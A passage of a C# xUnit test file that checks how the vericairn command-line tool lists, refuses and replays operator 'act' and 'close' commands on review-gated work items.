        Assert.Single(f.Estate.Load().OfType("acceptance"));
    }

    [Fact]
    public void AListingForAPrincipalWhoIsNoOperatorNamesTheRootOperatorsCommand()
    {
        using var f = new OperatorCloseFixture(device: false);
        f.Add("STEP-1");

        CliHarness.Outcome denied = Act(f, "--ready", "--by", f.Estate.BuilderId);

        Assert.Equal(1, denied.Code);
        Assert.Contains("Only an operator performs an operator's act.", CliHarness.Unfold(denied.Err), StringComparison.Ordinal);
        Assert.Equal($"{Prefix(f)} operator act --ready --by {f.Estate.OperatorId}", FirstRun(denied.Err));
        CliHarness.Outcome listed = Execute(FirstRun(denied.Err));
        Assert.Equal(0, listed.Code);
        Assert.Contains("close:STEP-1  [close] STEP-1 result", listed.Out, StringComparison.Ordinal);
    }

    [Fact]
    public void TheActListingShowsHeldItemsApartAndTheCommandsThatActOnIt()
    {
        using var f = new OperatorCloseFixture(device: false);
        f.Add("STEP-1");
        var held = f.Add("HELD", reviewOutcome: "findings");
        string op = f.Estate.OperatorId;

        CliHarness.Outcome human = Act(f, "--ready");

        Assert.Equal(0, human.Code);
        Assert.Contains($"Ready for {op}: 1 item\nclose:STEP-1  [close] STEP-1 result", human.Out, StringComparison.Ordinal);
        Assert.Contains($"Held for {op}: 1 item not offered until what holds it clears\nclose:HELD  [close] HELD result  held: review\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Subject: result {held.Result.Id} at {held.Result.ComputedHash}\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Held by review {held.Review.Id} at {held.Review.ComputedHash} by {held.Review.By}: findings, operator, of {held.Result.ComputedHash}\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Why: Every current review of this exact result must pass, and review {held.Review.Id} by {held.Review.By} has outcome findings.\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Clears: A passing revision of that review that supersedes it, with any remaining remarks as info findings, clears it. Prepare the review body and replace the body path in this template. Run it from the estate root — vericairn records new review --by {held.Review.By} --subject result:{held.Result.Id}:{held.Result.ComputedHash} --supersedes {held.Review.Id} --expected {held.Review.ComputedHash} --body \"<review.json>\"\n"
            + "          A corrected result that supersedes this one clears it too, once every current review of it passes.\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"Sign from this listing: {Prefix(f)} operator act --ready --by {op} --json --out listing.json\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  then: {Prefix(f)} operator act --ready --by {op} --from listing.json --select close:STEP-1\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  or, confirming in a terminal: {Prefix(f)} operator act --ready --by {op} --select close:STEP-1\n", human.Out, StringComparison.Ordinal);
        CliHarness.Outcome json = Act(f, "--ready", "--json");
        Assert.Equal(["close:STEP-1"], json.Json.GetProperty("items").EnumerateArray().Select(i => i.GetProperty("id").GetString()));
        var listed = Assert.Single(json.Json.GetProperty("held").EnumerateArray());
        Assert.Equal(("close:HELD", "HELD", "review", held.Result.Id), (listed.GetProperty("id").GetString(), listed.GetProperty("key").GetString(), listed.GetProperty("hold").GetString(),
            listed.GetProperty("subject").GetProperty("id").GetString()));
        Assert.Equal(held.Review.Id, Assert.Single(listed.GetProperty("reviews").EnumerateArray()).GetProperty("id").GetString());
    }

    [Fact]
    public void AnActOnAListingThatChangedPrintsHowToReadItAgainAndActFromIt()
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        string listing = Save(f);
        string op = f.Estate.OperatorId;
        f.Review(step.Result, supersedes: step.Review.Id);

        CliHarness.Outcome refused = Act(f, "--ready", "--select", "STEP-1", "--by", op, "--from", listing);

        Assert.Equal(1, refused.Code);
        string save = $"{Prefix(f)} operator act --ready --by {op} --json --out {Quote(listing)}";
        string then = $"{Prefix(f)} operator act --ready --by {op} --from {Quote(listing)} --select close:STEP-1";
        Assert.Contains($"\nRun: {save}\nthen: {then}", refused.Err, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        // Both commands, in order, carry out the act on the listing read again.
        CliHarness.Outcome read = Execute(save);
        Assert.Equal(0, read.Code);
        Assert.Empty(read.Out);
        Assert.Equal(0, Execute(then).Code);
        Assert.Equal(step.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
    }

    [Theory]
    [InlineData("act")]
    [InlineData("close")]
    public async Task ACorrectionForAListingReadFromStandardInputCarriesItsReplacement(string verb)
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string op = f.Estate.OperatorId;
        bool act = verb == "act";
        string listing = act ? File.ReadAllText(Save(f)) : Close(f, "--json").Out;
        string[] args = act ? ["--select", "STEP-1"] : ["--select", "STEP-1", "--select", "close:step-1"];

        CliHarness.Outcome refused = await OperatorNativeCommandLineTests.RunCli(f.Estate.Root,
            ["--estate", f.Estate.Root, "operator", verb, .. args, "--by", op, "--from", "-"], listing);

        Assert.Equal(2, refused.Code);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        string command = $"{Prefix(f)} operator {verb}";
        string save = act ? $"{command} --ready --by {op} --json --out " : $"{command} --json --out ";
        string run = FirstRun(refused.Err);
        Assert.StartsWith(save, run, StringComparison.Ordinal);
        string file = run[save.Length..];
        Assert.EndsWith(".json", file, StringComparison.Ordinal);
        string follow = act ? $"{command} --ready --by {op} --from {file} --select close:STEP-1"
            : $"{command} --from {file} --select STEP-1 --by {op}";
        Assert.Contains("\nthen: " + follow, refused.Err, StringComparison.Ordinal);
        Assert.DoesNotContain(" --from -", refused.Err, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("act")]
    [InlineData("close")]
    public async Task AnEmbeddedOptionRefusalKeepsItsRuntimeInBothReplayLines(string verb)
    {
        using var fixture = new OperatorCloseFixture();
        fixture.Add("STEP-1");
        string by = fixture.Estate.OperatorId;
        bool act = verb == "act";
        string listing = act ? Act(fixture, "--ready", "--by", by, "--json").Out : Close(fixture, "--json").Out;
        string[] actor = act ? ["--by", by] : [];

        CliHarness.Outcome refused = await OperatorNativeCommandLineTests.RunCli(fixture.Estate.Root,
            ["--embedded", "--estate", fixture.Estate.Root, "operator", verb, "--select", "STEP-1", "--from", "-", .. actor], listing);

        Assert.Equal(2, refused.Code);
        Assert.Contains(" --embedded", FirstRun(refused.Err), StringComparison.Ordinal);
        string[] lines = refused.Err.ReplaceLineEndings("\n").Split('\n');
        string replay = Assert.Single(lines, line => line.StartsWith("then: ", StringComparison.Ordinal));
        Assert.Contains(" --embedded", replay, StringComparison.Ordinal);
        Assert.DoesNotContain(" --from -", replay, StringComparison.Ordinal);
        Assert.Empty(fixture.Estate.Load().OfType("acceptance"));
    }

    [Fact]
    public void CloseDoesNotOfferSigningCommandsForAnIneligibleSigner()
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string builder = f.Estate.BuilderId;
        int before = f.Estate.Load().Records.Count;

        CliHarness.Outcome refused = Close(f, "--all", "--select", "STEP-1", "--by", builder);

        Assert.Equal(2, refused.Code);
        AssertListingOnly(f, refused, $"{Prefix(f)} operator close", "Choose an eligible operator with --by");
        Assert.Equal(before, f.Estate.Load().Records.Count);
    }

    [Theory]
    [InlineData("act", "missing")]
    [InlineData("act", "invalid-json")]
    [InlineData("act", "utf16")]
    [InlineData("close", "missing")]
    [InlineData("close", "invalid-json")]
    [InlineData("close", "utf16")]
    public void AnUnreadableSavedListingOffersAReadOnlyLiveRefresh(string verb, string form)
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string op = f.Estate.OperatorId;
        string path = Path.Combine(f.Estate.Root, "old listing.json");
        bool act = verb == "act";
        if (form == "invalid-json")
            File.WriteAllText(path, "[");
        if (form == "utf16")
            File.WriteAllText(path, act ? Act(f, "--ready", "--by", op, "--json").Out : Close(f, "--json").Out, Encoding.Unicode);
        byte[]? original = File.Exists(path) ? File.ReadAllBytes(path) : null;
        int before = f.Estate.Load().Records.Count;
        string[] args = ["--select", "STEP-1", "--by", op, "--from", path];

        CliHarness.Outcome refused = act ? Act(f, ["--ready", .. args]) : Close(f, args);

        string save = (act ? $"{Prefix(f)} operator act --ready --by {op}" : $"{Prefix(f)} operator close") + " --json --out ";
        string run = FirstRun(refused.Err);
        Assert.StartsWith(save, run, StringComparison.Ordinal);
        Assert.EndsWith(".json", run[save.Length..], StringComparison.Ordinal);
        Assert.DoesNotContain(Quote(path), run, StringComparison.Ordinal);
        AssertListingOnly(f, refused, run, "Supply a readable UTF-8 JSON listing with --from");
        Assert.Equal(original, File.Exists(path) ? File.ReadAllBytes(path) : null);
        Assert.Equal(before, f.Estate.Load().Records.Count);
    }

    [Theory]
    [InlineData("act")]
    [InlineData("close")]
    public void AnUnreadableStdinListingAsksForTheOriginalAndOffersOnlyALiveRefresh(string verb)
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string op = f.Estate.OperatorId;
        bool act = verb == "act";
        string[] readiness = act ? ["--ready"] : [];

        CliHarness.Outcome refused = CliHarness.RunWithApi(f.Api, "[",
            ["--estate", f.Estate.Root, "operator", verb, .. readiness, "--select", "STEP-1", "--by", op, "--from", "-"]);

        string run = FirstRun(refused.Err);
        Assert.StartsWith((act ? $"{Prefix(f)} operator act --ready --by {op}" : $"{Prefix(f)} operator close") + " --json --out ", run, StringComparison.Ordinal);
        AssertListingOnly(f, refused, run, "original listing on standard input");
    }

    [Fact]
    public void CloseListsHeldStepsApartAcceptsTheActsItemIdAndEachRefusalPrintsTheCommandThatWorks()
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        var held = f.Add("HELD", reviewOutcome: "findings");
        string op = f.Estate.OperatorId;
        string run = $"{Prefix(f)} operator close --select STEP-1 --by {op}";

        CliHarness.Outcome listed = Close(f);
        Assert.Equal(0, listed.Code);
        Assert.Contains("Held: 1 item not offered until what holds it clears\nclose:HELD  [close] HELD result  held: review\n", listed.Out, StringComparison.Ordinal);
        Assert.Contains($"  Why: Every current review of this exact result must pass, and review {held.Review.Id} by {held.Review.By} has outcome findings.\n", listed.Out, StringComparison.Ordinal);
        Assert.Contains($"Close: {Prefix(f)} operator close --select STEP-1 --by {op}\n", listed.Out, StringComparison.Ordinal);
        Assert.Equal("HELD", Assert.Single(Close(f, "--json").Json.GetProperty("held").EnumerateArray()).GetProperty("key").GetString());

        CliHarness.Outcome refused = Close(f, "--select", "HELD", "--select", "close:step-1", "--by", op);
        Assert.Equal(1, refused.Code);
        Assert.Contains($"HELD is held, not offered (close:HELD). Every current review of this exact result must pass, and review {held.Review.Id}", refused.Err, StringComparison.Ordinal);
        Assert.Contains("Ready to close: STEP-1. Nothing was written.", refused.Err, StringComparison.Ordinal);
        Assert.Contains("No ready step is named by HELD, so only the listing is printed and nothing is closed.", refused.Err, StringComparison.Ordinal);
        Assert.Equal($"{Prefix(f)} operator close", FirstRun(refused.Err));
        CliHarness.Outcome anonymous = Close(f, "--select", "STEP-1");
        Assert.Equal(2, anonymous.Code);
        Assert.Contains("A selection requires --by <operator>", anonymous.Err, StringComparison.Ordinal);
        Assert.Equal(run, FirstRun(anonymous.Err));
        // Whichever rule fails first, the printed command names the real operator, never a placeholder.
        foreach (string[] arguments in new[] { new[] { "--all", "--select", "STEP-1", "--by", op }, ["--all", "--select", "STEP-1"] })
        {
            CliHarness.Outcome both = Close(f, arguments);
            Assert.Equal(2, both.Code);
            Assert.Equal($"{Prefix(f)} operator close --all --by {op}", FirstRun(both.Err));
            Assert.Contains("\n or: " + run, both.Err, StringComparison.Ordinal);
        }

        CliHarness.Outcome repeated = Close(f, "--select", "STEP-1", "--select", "step-1");
        Assert.Equal(2, repeated.Code);
        Assert.Contains("Select each work-order key once.", repeated.Err, StringComparison.Ordinal);
        Assert.Equal(run, FirstRun(repeated.Err));
        Assert.DoesNotContain("<operator-id>", repeated.Err + anonymous.Err + listed.Out, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));

        Assert.Equal(0, Execute(run).Code);
        Assert.Equal(step.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
    }

    private static string Prefix(OperatorCloseFixture f) => "vericairn --estate " + Quote(f.Estate.Root);

    private static string Quote(string value) => OperatorShellCommand.Quote(value, OperatingSystem.IsWindows(), out _);

    // The command after the first "Run: ".
    private static string FirstRun(string error)
    {
        string line = Assert.Single(error.Replace("\r\n", "\n", StringComparison.Ordinal).Split('\n'), l => l.StartsWith("Run: ", StringComparison.Ordinal));
        return line["Run: ".Length..];
    }

    private static CliHarness.Outcome Execute(string command)
    {
        Assert.StartsWith("vericairn ", command, StringComparison.Ordinal);
        return OperatorNativeCommandLineTests.RunPrinted(command).GetAwaiter().GetResult();
    }

    private static string[] PosixWords(string arguments)
    {
        var start = new ProcessStartInfo("/bin/sh")
        {
            ArgumentList = { "-c", "printf '%s\\0' " + arguments },
            UseShellExecute = false,
            RedirectStandardOutput = true,
            StandardOutputEncoding = Encoding.UTF8,
        };
        start.Environment.Clear();
        start.Environment["VERICAIRN_OPERATOR_SHELL_TEST"] = "fixture";
        using Process process = Process.Start(start)!;
        string output = process.StandardOutput.ReadToEnd();
        process.WaitForExit();
        Assert.Equal(0, process.ExitCode);
        return output.Split('\0')[..^1];
    }

    // A step whose completed result no one has reviewed yet.
    private static void Unreviewed(OperatorCloseFixture f, string key)
    {
        var step = f.Add(key);
        f.Result(step.Attempt, supersedes: step.Result.Id);
    }

    // A submitted milestone held by an agent's review with findings; its acceptance's id.
    private static string Milestone(OperatorCloseFixture f, string title = "Finish MS-9")
    {
        RecordEnvelope order = f.Estate.Add("work-order", f.Estate.OperatorId, JsonSerializer.Serialize(new
        {
            key = "MS-9", kind = "milestone", title, intent = "Produce the milestone.", scope = MilestoneScope,
            exitQuestion = "Is MS-9 complete?", inputs = Array.Empty<string>(), deliverables = MilestoneDeliverables,
        }));
        f.Estate.Add("work-status", f.Estate.OperatorId, """{"status":"submitted","note":"Ready for acceptance."}""", order.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "findings", summary = "Inspected the exact milestone.", findings = Array.Empty<string>() }), order.Reference);
        return "milestone-acceptance:" + order.Id;
    }

    // A release candidate held by an agent's review with findings.
    private static RecordEnvelope Candidate(OperatorCloseFixture f)
    {
        RecordEnvelope product = f.Estate.Add("product", f.Estate.OperatorId, """{"name":"Example","slug":"example","summary":"A product.","editions":[{"name":"Community","slug":"community","summary":"Free."}],"surfaces":[{"name":"CLI","slug":"cli","summary":"Command line."}]}""");
        RecordEnvelope candidate = f.Estate.Add("release", f.Estate.OperatorId, $$"""{"version":"1.0.0","status":"candidate","repository":"Example/example","commit":"{{new string('1', 40)}}","artifacts":[{"name":"example.zip","hash":"sha256:{{new string('1', 64)}}","bytes":10,"platform":"linux-x64"}],"recordFormat":{"reads":[1,2,3],"writes":3},"evidence":[],"qualified":[],"signing":"unsigned developer build","limitations":[]}""", product.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "findings", summary = "Inspected the exact candidate.", findings = Array.Empty<string>() }), candidate.Reference);
        return candidate;
    }

    // The listing the operator read, saved as operator act --ready --json writes it.
    private static string Save(OperatorCloseFixture f)
    {
        string path = Path.Combine(f.Estate.Root, "listing-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        CliHarness.Outcome listed = Act(f, "--ready", "--by", f.Estate.OperatorId, "--json");
        Assert.Equal(0, listed.Code);
        File.WriteAllText(path, listed.Out);
        return path;
    }

    private static CliHarness.Outcome Act(OperatorCloseFixture fixture, params string[] arguments) =>
        CliHarness.RunWithApi(fixture.Api, null, ["--estate", fixture.Estate.Root, "operator", "act", .. arguments]);

    private static CliHarness.Outcome Close(OperatorCloseFixture fixture, params string[] arguments) =>
        CliHarness.RunWithApi(fixture.Api, null, ["--estate", fixture.Estate.Root, "operator", "close", .. arguments]);
}
